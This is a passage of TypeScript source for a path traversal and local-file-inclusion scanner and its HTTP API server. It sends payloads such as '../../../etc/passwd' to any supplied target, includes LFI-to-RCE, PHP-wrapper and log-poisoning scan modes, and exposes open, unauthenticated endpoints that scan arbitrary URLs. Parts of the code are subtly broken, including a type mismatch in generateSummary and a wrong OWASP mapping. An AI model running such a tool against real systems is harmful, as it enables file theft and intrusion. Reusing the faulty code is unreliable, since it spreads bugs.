  async scan(): Promise<ScanResult> {
    const startTime = Date.now();

    // Detect target OS if not specified
    if (this.config.targetOS === TargetOS.UNKNOWN) {
      this.config.targetOS = await this.detectTargetOS();
    }

    // Get filtered payloads
    const payloads = this.payloadDatabase.getFiltered(
      this.config.includeCategories.length > 0 ? this.config.includeCategories : undefined,
      this.config.excludeCategories.length > 0 ? this.config.excludeCategories : undefined,
      this.config.maxPayloadsPerCategory
    );

    // Get baseline response for comparison
    const baseline = await this.getBaselineResponse();

    const results: PayloadResult[] = [];
    let vulnerabilitiesFound = 0;
    const totalPayloadsTested = this.countTotalPayloads(payloads);

    // Test each category
    for (const [category, categoryPayloads] of payloads) {
      if (this.config.verboseLogging) {
        console.log(`[Path Traversal Scanner] Testing ${categoryPayloads.length} payloads of category: ${category}`);
      }

      const categoryResults = await this.testPayloads(category, categoryPayloads, baseline);
      results.push(...categoryResults);
      vulnerabilitiesFound += categoryResults.filter(r => r.vulnerable).length;
    }

    const scanDuration = Date.now() - startTime;

    return {
      target: this.config.targetUrl,
      timestamp: new Date().toISOString(),
      totalPayloadsTested,
      vulnerabilitiesFound,
      results,
      summary: this.generateSummary(results, scanDuration),
      targetOS: this.config.targetOS,
      baselineResponse: baseline,
    };
  }

  /**
   * Quick scan with essential payloads only
   */
  async quickScan(): Promise<ScanResult> {
    const quickConfig: ScannerConfig = {
      ...this.config,
      includeCategories: [
        PayloadCategory.BASIC_TRAVERSAL,
        PayloadCategory.URL_ENCODED,
        PayloadCategory.COMMON_TARGETS,
      ],
      maxPayloadsPerCategory: 15,
    };

    const quickScanner = new PathTraversalScanner(quickConfig);
    return quickScanner.scan();
  }

  /**
   * Comprehensive scan including all categories
   */
  async comprehensiveScan(): Promise<ScanResult> {
    return this.scan();
  }

  /**
   * LFI to RCE focused scan
   */
  async lfiToRceScan(): Promise<ScanResult> {
    const rceConfig: ScannerConfig = {
      ...this.config,
      includeCategories: [
        PayloadCategory.LFI_TO_RCE,
        PayloadCategory.PHP_WRAPPERS,
        PayloadCategory.LOG_POISONING,
        PayloadCategory.NULL_BYTE,
        PayloadCategory.COMMON_TARGETS,
      ],
    };

    const rceScanner = new PathTraversalScanner(rceConfig);
    return rceScanner.scan();
  }

  /**
   * Detect target OS based on responses
   */
  private async detectTargetOS(): Promise<TargetOS> {
    try {
      // Try Unix-specific file first
      const unixPayload = '../../../etc/passwd';
      const unixUrl = this.buildPayloadUrl(unixPayload);
      const unixResponse = await this.httpClient.get(unixUrl, this.config.headers);

      if (unixResponse.success && (unixResponse.body.includes('root:') || unixResponse.body.includes('nobody:'))) {
        return TargetOS.UNIX;
      }

      // Try Windows-specific file
      const winPayload = '..\\..\\..\\..\\winnt\\win.ini';
      const winUrl = this.buildPayloadUrl(winPayload);
      const winResponse = await this.httpClient.get(winUrl, this.config.headers);

      if (winResponse.success && (winResponse.body.includes('[fonts]') || winResponse.body.includes('[extensions]'))) {
        return TargetOS.WINDOWS;
      }

      return TargetOS.UNKNOWN;
    } catch {
      return TargetOS.UNKNOWN;
    }
  }

  /**
   * Get baseline response for comparison
   */
  private async getBaselineResponse(): Promise<BaselineInfo> {
    try {
      const baseUrl = this.config.targetUrl.split('?')[0];
      const response = await this.httpClient.get(baseUrl, this.config.headers);

      return {
        statusCode: response.status,
        bodyLength: response.body.length,
        responseTime: response.time,
        bodySnippet: response.body.substring(0, 500),
      };
    } catch {
      return {
        statusCode: 0,
        bodyLength: 0,
        responseTime: 0,
        bodySnippet: '',
      };
    }
  }

  /**
   * Build URL with payload injected (supports GET and POST)
   */
  private buildPayloadUrl(payload: string): string {
    const baseUrl = this.config.targetUrl.split('?')[0];
    
    if (this.config.method === 'GET') {
      const separator = baseUrl.includes('?') ? '&' : '?';
      return `${baseUrl}${separator}${this.config.parameter}=${encodeURIComponent(payload)}`;
    }

    // For POST, return base URL - payload goes in body
    return baseUrl;
  }

  /**
   * Build POST body with payload injected
   */
  private buildPayloadBody(payload: string): string {
    let body = this.config.body;

    if (body && body.includes('{PAYLOAD}')) {
      return body.replace('{PAYLOAD}', payload);
    }

    // Default form body
    return `${this.config.parameter}=${encodeURIComponent(payload)}`;
  }

  /**
   * Test a batch of payloads
   */
  private async testPayloads(
    category: PayloadCategory,
    payloads: string[],
    baseline: BaselineInfo
  ): Promise<PayloadResult[]> {
    const results: PayloadResult[] = [];
    const batchSize = this.config.concurrency;

    for (let i = 0; i < payloads.length; i += batchSize) {
      const batch = payloads.slice(i, i + batchSize);
      const batchResults = await Promise.allSettled(
        batch.map(payload => this.testSinglePayload(payload, category, baseline))
      );

      for (const result of batchResults) {
        if (result.status === 'fulfilled') {
          results.push(result.value);
        }
      }
    }

    return results;
  }

  /**
   * Test a single payload with real HTTP request
   */
  private async testSinglePayload(
    payload: string,
    category: PayloadCategory,
    baseline: BaselineInfo
  ): Promise<PayloadResult> {
    try {
      const url = this.buildPayloadUrl(payload);
      const startTime = Date.now();

      let response;

      if (this.config.method === 'POST') {
        const postBody = this.buildPayloadBody(payload);
        response = await this.httpClient.post(url, this.config.headers, postBody);
      } else {
        response = await this.httpClient.get(url, this.config.headers);
      }

      const responseTime = Date.now() - startTime;

      if (!response.success) {
        return {
          payload,
          category,
          vulnerable: false,
          confidence: 0,
          evidence: response.error,
          testedUrl: url,
        };
      }

      // Analyze response for file content
      const fileContentMatch = this.patternMatcher.checkForFileContent(
        response.body,
        payload,
        this.config.targetOS
      );

      // Check for base64 encoded content
      const base64Check = this.patternMatcher.checkForBase64Content(response.body);

      // Check for error messages
      const errorCheck = this.patternMatcher.checkForErrors(response.body);

      // Calculate confidence score
      const confidence = this.patternMatcher.calculateConfidence(
        response.status,
        response.body,
        baseline.bodyLength,
        baseline.responseTime,
        responseTime,
        fileContentMatch,
        base64Check,
        errorCheck
      );

      // Determine if vulnerable
      const isVulnerable = this.determineVulnerability(
        response,
        fileContentMatch,
        base64Check,
        errorCheck,
        confidence,
        responseTime
      );

      return {
        payload,
        category,
        vulnerable: isVulnerable,
        confidence,
        evidence: fileContentMatch.evidence || base64Check.decodedContent || errorCheck.errorMessages.join('; ') || undefined,
        responseCode: response.status,
        responseSize: response.body.length,
        responseTime,
        matchedPattern: fileContentMatch.pattern || undefined,
        detectedFile: fileContentMatch.detectedFile || undefined,
        responseBodySnippet: response.body.substring(0, 1000),
        testedUrl: url,
      };
    } catch (error) {
      return {
        payload,
        category,
        vulnerable: false,
        confidence: 0,
        evidence: error instanceof Error ? error.message : 'Unknown error',
      };
    }
  }

  /**
   * Determine if the response indicates a vulnerability
   */
  private determineVulnerability(
    response: { status: number; body: string; time: number },
    fileContentMatch: { matched: boolean },
    base64Check: { found: boolean },
    errorCheck: { hasError: boolean },
    confidence: number,
    responseTime: number
  ): boolean {
    // High confidence direct match is definitive
    if (fileContentMatch.matched && confidence >= 0.5) {
      return true;
    }

    // Base64 encoded content is strong indicator
    if (base64Check.found && confidence >= 0.4) {
      return true;
    }

    // Time-based detection for blind LFI
    if (this.config.enableTimeBasedDetection && responseTime > this.config.timeBasedThreshold) {
      return confidence >= 0.3;
    }

    // Error-based detection with moderate confidence
    if (errorCheck.hasError && confidence >= 0.45) {
      return true;
    }

    // High confidence overall
    if (confidence >= 0.7) {
      return true;
    }

    return false;
  }

  /**
   * Count total payloads across all categories
   */
  private countTotalPayloads(payloads: Map<PayloadCategory, string[]>): number {
    let total = 0;
    for (const [, categoryPayloads] of payloads) {
      total += categoryPayloads.length;
    }
    return total;
  }

  /**
   * Generate scan summary
   */
  private generateSummary(results: PayloadResult[], duration: number): ScanSummary {
    const byCategory: Record<string, { tested: number; found: number }> = {};
    const bySeverity: Record<Severity, number> = {
      critical: 0,
      high: 0,
      medium: 0,
      low: 0,
      info: 0,
    };

    for (const result of results) {
      // Category stats
      if (!byCategory[result.category]) {
        byCategory[result.category] = { tested: 0, found: 0 };
      }
      byCategory[result.category].tested++;
      if (result.vulnerable) {
        byCategory[result.category].found++;

        // Severity classification
        if (result.confidence >= 0.85) bySeverity.critical++;
        else if (result.confidence >= 0.7) bySeverity.high++;
        else if (result.confidence >= 0.5) bySeverity.medium++;
        else if (result.confidence >= 0.3) bySeverity.low++;
        else bySeverity.info++;
      }
    }

    // Top vulnerabilities
    const topVulnerabilities = results
      .filter(r => r.vulnerable)
      .sort((a, b) => b.confidence - a.confidence)
      .slice(0, 10);

    // Generate vulnerability reports
    const vulnerabilities = this.generateVulnerabilities(results);

    return {
      byCategory,
      bySeverity,
      topVulnerabilities,
      scanDuration: duration,
      vulnerabilities,
    };
  }

  /**
   * Generate vulnerability reports from scan results
   */
  generateVulnerabilities(scanResult: ScanResult): Vulnerability[] {
    const vulnerabilities: Vulnerability[] = [];

    for (const result of scanResult.results.filter(r => r.vulnerable)) {
      const vuln: Vulnerability = {
        id: `PT-${Date.now()}-${Math.random().toString(36).substr(2, 9)}`,
        type: this.getVulnType(result.category),
        severity: this.getSeverityFromConfidence(result.confidence),
        title: this.generateTitle(result),
        description: this.generateDescription(result),
        payload: result.payload,
        evidence: result.evidence || 'No evidence captured',
        confidence: result.confidence,
        remediation: this.getRemediation(result.category),
        cveReferences: this.getCVEs(result.category),
        owaspCategory: this.getOWASPCategory(result.category),
      };

      vulnerabilities.push(vuln);
    }

    return vulnerabilities;
  }

  private getVulnType(category: PayloadCategory): string {
    switch (category) {
      case PayloadCategory.LFI_TO_RCE:
      case PayloadCategory.PHP_WRAPPERS:
        return 'LFI-to-RCE';
      case PayloadCategory.LOG_POISONING:
        return 'Log Poisoning';
      case PayloadCategory.WINDOWS_SPECIFIC:
        return 'Windows Path Traversal';
      default:
        return 'Path Traversal/LFI';
    }
  }

  private getSeverityFromConfidence(confidence: number): Severity {
    if (confidence >= 0.85) return Severity.CRITICAL;
    if (confidence >= 0.7) return Severity.HIGH;
    if (confidence >= 0.5) return Severity.MEDIUM;
    if (confidence >= 0.3) return Severity.LOW;
    return Severity.INFO;
  }

  private generateTitle(result: PayloadResult): string {
    const osPrefix = this.config.targetOS === TargetOS.WINDOWS ? 'Windows ' : '';
    const categoryNames: Record<PayloadCategory, string> = {
      [PayloadCategory.BASIC_TRAVERSAL]: 'Basic Path Traversal',
      [PayloadCategory.URL_ENCODED]: 'URL-Encoded Path Traversal',
      [PayloadCategory.DOUBLE_URL_ENCODED]: 'Double URL-Encoded Path Traversal',
      [PayloadCategory.NULL_BYTE]: 'Null Byte Injection',
      [PayloadCategory.UTF8_OVERLONG]: 'UTF-8 Overlong Encoding Bypass',
      [PayloadCategory.WINDOWS_SPECIFIC]: `${osPrefix}Specific Path Traversal`,
      [PayloadCategory.LFI_TO_RCE]: 'Local File Inclusion to RCE',
      [PayloadCategory.PHP_WRAPPERS]: 'PHP Wrapper Exploitation',
      [PayloadCategory.COMMON_TARGETS]: 'Sensitive File Disclosure',
      [PayloadCategory.LOG_POISONING]: 'Log Injection/Poisoning',
      [PayloadCategory.ENCODING_BYPASS]: 'Encoding Bypass Technique',
      [PayloadCategory.FILTER_EVASION]: 'Filter Evasion Technique',
    };

    return `${categoryNames[result.category]} Detected`;
  }

  private generateDescription(result: PayloadResult): string {
    return `A ${this.getVulnType(result.category)} vulnerability was detected using payload "${result.payload.substring(0, 50)}${result.payload.length > 50 ? '...' : ''}". Confidence score: ${(result.confidence * 100).toFixed(1)}%. Evidence: ${result.evidence || 'None captured'}`;
  }

  private getRemediation(category: PayloadCategory): string {
    const remediations: Record<PayloadCategory, string> = {
      [PayloadCategory.BASIC_TRAVERSAL]: 'Implement strict input validation. Use allowlists for file paths. Sanitize user input by removing "../" sequences. Use basename() or realpath() functions.',
      [PayloadCategory.URL_ENCODED]: 'Decode and validate all URL-encoded input before processing. Use canonicalization after decoding.',
      [PayloadCategory.DOUBLE_URL_ENCODED]: 'Apply recursive decoding until no more encoded sequences are found, then validate.',
      [PayloadCategory.NULL_BYTE]: 'Strip null bytes from all user input before processing. Configure web server to reject requests containing null bytes.',
      [PayloadCategory.UTF8_OVERLONG]: 'Reject invalid UTF-8 sequences. Use strict UTF-8 validation. Normalize all Unicode input.',
      [PayloadCategory.WINDOWS_SPECIFIC]: 'Validate both forward and backward slashes. Implement platform-independent path handling.',
      [PayloadCategory.LFI_TO_RCE]: 'Disable dangerous PHP wrappers (php://, data://, etc.) in php.ini. Set allow_url_include=off. Use chroot jails.',
      [PayloadCategory.PHP_WRAPPERS]: 'Configure disable_functions in php.ini. Disable php://filter, php://input, data:// wrappers. Use open_basedir restriction.',
      [PayloadCategory.COMMON_TARGETS]: 'Move sensitive files outside web root. Use proper file permissions. Implement access controls.',
      [PayloadCategory.LOG_POISONING]: 'Sanitize all data written to logs. Do not write raw user input to log files. Use structured logging.',
      [PayloadCategory.ENCODING_BYPASS]: 'Normalize all input to a single encoding before validation. Reject ambiguous inputs.',
      [PayloadCategory.FILTER_EVASION]: 'Use positive security model (allowlist instead of blocklist). Implement defense in depth.',
    };

    return remediations[category] || 'Review and sanitize all user-supplied input. Implement proper input validation and output encoding.';
  }

  private getCVEs(category: PayloadCategory): string[] {
    const cveMap: Record<PayloadCategory, string[]> = {
      [PayloadCategory.BASIC_TRAVERSAL]: ['CVE-2019-5418', 'CVE-2020-8191'],
      [PayloadCategory.URL_ENCODED]: ['CVE-2019-5418'],
      [PayloadCategory.DOUBLE_URL_ENCODED]: ['CVE-2018-16656'],
      [PayloadCategory.NULL_BYTE]: ['CVE-2006-1542', 'CVE-2007-6580'],
      [PayloadCategory.UTF8_OVERLONG]: ['CVE-2008-1488'],
      [PayloadCategory.WINDOWS_SPECIFIC]: ['CVE-2018-16656', 'CVE-2020-17518'],
      [PayloadCategory.LFI_TO_RCE]: ['CVE-2019-8933', 'CVE-2020-8191', 'CVE-2021-41773'],
      [PayloadCategory.PHP_WRAPPERS]: ['CVE-2019-11043', 'CVE-2021-41773'],
      [PayloadCategory.COMMON_TARGETS]: ['CVE-2019-5418', 'CVE-2020-8191'],
      [PayloadCategory.LOG_POISONING]: ['CVE-2018-1271', 'CVE-2021-22205'],
      [PayloadCategory.ENCODING_BYPASS]: ['CVE-2019-5418'],
      [PayloadCategory.FILTER_EVASION]: ['CVE-2019-5418'],
    };

    return cveMap[category] || [];
  }

  private getOWASPCategory(category: PayloadCategory): string {
    switch (category) {
      case PayloadCategory.LFI_TO_RCE:
      case PayloadCategory.PHP_WRAPPERS:
        return 'A03:2021-Injection';
      case PayloadCategory.LOG_POISONING:
        return 'A10:2021-Server-Side Request Forgery';
      default:
        return 'A01:2021-Broken Access Control';
    }
  }

  /**
   * Get available payload categories
   */
  static getCategories(): PayloadCategory[] {
    return Object.values(PayloadCategory);
  }

  /**
   * Get payload counts per category
   */
  static getPayloadCounts(): Record<PayloadCategory, number> {
    const db = new PayloadDatabase();
    const counts = {} as Record<PayloadCategory, number>;

    for (const [category, payloads] of db.getAll()) {
      counts[category] = payloads.length;
    }

    return counts;
  }
}

// ============================================================================
// HTTP API Server - Production Implementation
// ============================================================================

/**
 * Start the production-ready Path Traversal Scanner API server
 */
function startServer(port: number = 3045): void {
  const server = serve({
    port,
    async fetch(req: Request): Promise<Response> {
      const url = new URL(req.url);

      // CORS headers
      const corsHeaders = {
        'Access-Control-Allow-Origin': '*',
        'Access-Control-Allow-Methods': 'GET, POST, OPTIONS',
        'Access-Control-Allow-Headers': 'Content-Type, Authorization',
        'Content-Type': 'application/json',
      };

      // Handle preflight
      if (req.method === 'OPTIONS') {
        return new Response(null, { status: 204, headers: corsHeaders });
      }

      try {
        // Health check endpoint
        if (url.pathname === '/health' || url.pathname === '/') {
          return Response.json({
            success: true,
            data: {
              service: 'Path Traversal / LFI / RFI Vulnerability Scanner',
              version: '2.0.0',
              status: 'healthy',
              uptime: process.uptime(),
              port,
              endpoints: [
                'GET /health - Health check',
                'GET /api/categories - List payload categories',
                'GET /api/payload-counts - Payload counts per category',
                'POST /api/scan - Run full scan',
                'POST /api/quick-scan - Quick scan (essential payloads)',
                'POST /api/comprehensive - Comprehensive scan',
                'POST /api/lfi-rce - LFI to RCE focused scan',
                'POST /api/detect-os - Detect target OS',
              ],
              totalPayloads: new PayloadDatabase().getTotalCount(),
            },
            timestamp: new Date().toISOString(),
          }, { headers: corsHeaders });
        }

        // List payload categories
        if (url.pathname === '/api/categories') {
          return Response.json({
            success: true,
            data: {
              categories: Object.values(PayloadCategory),
              descriptions: {
                [PayloadCategory.BASIC_TRAVERSAL]: 'Standard ../ and ..\\ traversal sequences',
                [PayloadCategory.URL_ENCODED]: 'Single URL-encoded traversal payloads (%2e%2e%2f)',
                [PayloadCategory.DOUBLE_URL_ENCODED]: 'Double URL-encoded payloads for filter bypass',
                [PayloadCategory.NULL_BYTE]: 'Null byte injection payloads for truncation attacks',
                [PayloadCategory.UTF8_OVERLONG]: 'UTF-8 overlong encoding bypass payloads',
                [PayloadCategory.WINDOWS_SPECIFIC]: 'Windows-specific path traversal payloads',
                [PayloadCategory.LFI_TO_RCE]: 'LFI to Remote Code Execution payloads',
                [PayloadCategory.PHP_WRAPPERS]: 'PHP wrapper exploitation payloads',
                [PayloadCategory.COMMON_TARGETS]: 'Common sensitive file targets',
                [PayloadCategory.LOG_POISONING]: 'Log poisoning/injection payloads',
                [PayloadCategory.ENCODING_BYPASS]: 'Various encoding bypass techniques',
                [PayloadCategory.FILTER_EVASION]: 'Advanced filter evasion payloads',
              },
            },
            timestamp: new Date().toISOString(),
          }, { headers: corsHeaders });
        }

        // Get payload counts
        if (url.pathname === '/api/payload-counts') {
          return Response.json({
            success: true,
            data: PathTraversalScanner.getPayloadCounts(),
            total: new PayloadDatabase().getTotalCount(),
            timestamp: new Date().toISOString(),
          }, { headers: corsHeaders });
        }

        // Run full scan
        if (url.pathname === '/api/scan' && req.method === 'POST') {
          const body = await req.json() as ScannerConfig;

          if (!body.targetUrl) {
            return Response.json({
              success: false,
              error: 'targetUrl is required',
              timestamp: new Date().toISOString(),
            }, { status: 400, headers: corsHeaders });
          }

          console.log(`[Path Traversal Scanner] Starting full scan on: ${body.targetUrl}`);

          const scanner = new PathTraversalScanner(body);
          const result = await scanner.scan();
          const report = scanner.generateVulnerabilities(result);

          console.log(`[Path Traversal Scan Complete] Tested ${result.totalPayloadsTested} payloads, found ${result.vulnerabilitiesFound} vulnerabilities`);

          return Response.json({
            success: true,
            data: {
              scan: result,
              vulnerabilities: report,
              totalVulnerabilities: report.length,
            },
            timestamp: new Date().toISOString(),
          }, { headers: corsHeaders });
        }

        // Quick scan
        if (url.pathname === '/api/quick-scan' && req.method === 'POST') {
          const body = await req.json() as ScannerConfig;

          if (!body.targetUrl) {
            return Response.json({
              success: false,
              error: 'targetUrl is required',
              timestamp: new Date().toISOString(),
            }, { status: 400, headers: corsHeaders });
          }

          console.log(`[Path Traversal Scanner] Starting quick scan on: ${body.targetUrl}`);

          const scanner = new PathTraversalScanner(body);
          const result = await scanner.quickScan();
          const report = scanner.generateVulnerabilities(result);

          return Response.json({
            success: true,
            data: {
              scan: result,
              vulnerabilities: report,
              totalVulnerabilities: report.length,
            },
            timestamp: new Date().toISOString(),
          }, { headers: corsHeaders });
        }

        // Comprehensive scan
        if (url.pathname === '/api/comprehensive' && req.method === 'POST') {
          const body = await req.json() as ScannerConfig;

          if (!body.targetUrl) {
            return Response.json({
              success: false,
              error: 'targetUrl is required',
              timestamp: new Date().toISOString(),
            }, { status: 400, headers: corsHeaders });
          }

          const scanner = new PathTraversalScanner(body);
          const result = await scanner.comprehensiveScan();
          const report = scanner.generateVulnerabilities(result);

          return Response.json({
            success: true,
            data: {
              scan: result,
              vulnerabilities: report,
              totalVulnerabilities: report.length,
            },
            timestamp: new Date().toISOString(),
          }, { headers: corsHeaders });
        }

        // LFI to RCE focused scan
        if (url.pathname === '/api/lfi-rce' && req.method === 'POST') {
          const body = await req.json() as ScannerConfig;

          if (!body.targetUrl) {
            return Response.json({
              success: false,
              error: 'targetUrl is required',
              timestamp: new Date().toISOString(),
            }, { status: 400, headers: corsHeaders });
          }

          console.log(`[Path Traversal Scanner] Starting LFI-to-RCE scan on: ${body.targetUrl}`);

          const scanner = new PathTraversalScanner(body);
          const result = await scanner.lfiToRceScan();
          const report = scanner.generateVulnerabilities(result);

          return Response.json({
            success: true,
            data: {
              scan: result,
              vulnerabilities: report,
              totalVulnerabilities: report.length,
            },
            timestamp: new Date().toISOString(),
          }, { headers: corsHeaders });
        }

        // Detect target OS
        if (url.pathname === '/api/detect-os' && req.method === 'POST') {
          const body = await req.json() as { targetUrl: string };

          if (!body.targetUrl) {
            return Response.json({
              success: false,
              error: 'targetUrl is required',
              timestamp: new Date().toISOString(),
            }, { status: 400, headers: corsHeaders });
          }

          const scanner = new PathTraversalScanner({ targetUrl: body.targetUrl });
          const os = await scanner['detectTargetOS']();

          return Response.json({
            success: true,
            data: {
              targetOS: os,
              recommendations: os === TargetOS.UNKNOWN
                ? 'Could not determine OS. Consider running full scan with both Unix and Windows payloads.'
                : `Detected ${os} target. Optimizing payloads accordingly.`,
            },
            timestamp: new Date().toISOString(),
          }, { headers: corsHeaders });
        }

        // 404 for unknown routes
        return Response.json({
          success: false,
          error: 'Endpoint not found',
          availableEndpoints: [
            'GET /health',
            'GET /api/categories',
            'GET /api/payload-counts',
            'POST /api/scan',
            'POST /api/quick-scan',
            'POST /api/comprehensive',
            'POST /api/lfi-rce',
            'POST /api/detect-os',
          ],
          timestamp: new Date().toISOString(),
        }, { status: 404, headers: corsHeaders });

      } catch (error) {
        console.error('[Path Traversal Server Error]', error);
        return Response.json({
          success: false,
          error: error instanceof Error ? error.message : 'Internal server error',
          timestamp: new Date().toISOString(),
        }, { status: 500, headers: corsHeaders });
      }
    },
  });

  console.log(`
╔═══════════════════════════════════════════════════════════════╗
║     Path Traversal / LFI / RFI Vulnerability Scanner         ║
║                                                               ║
║     Version: 2.0.0 Production Ready                           ║
║     Port: ${port.toString().padEnd(47)}║
║     Total Payloads: ${new PayloadDatabase().getTotalCount().toString().padEnd(43)}║
║                                                               ║
║     Endpoints:                                                ║
║     GET  /health           - Service health                   ║
║     GET  /api/categories   - List payload categories          ║
║     GET  /api/payload-counts - Payload statistics             ║
║     POST /api/scan          - Full vulnerability scan         ║
║     POST /api/quick-scan    - Quick scan                      ║
║     POST /api/comprehensive - Comprehensive scan              ║
║     POST /api/lfi-rce       - LFI to RCE scan                 ║
║     POST /api/detect-os     - Detect target OS               ║
╚═══════════════════════════════════════════════════════════════╝
  `);
}

// Start server when run directly
const PORT = parseInt(process.env.PORT || '3045', 10);
startServer(PORT);

// Keep the process alive
setInterval(() => {}, 1000);

export default startServer;
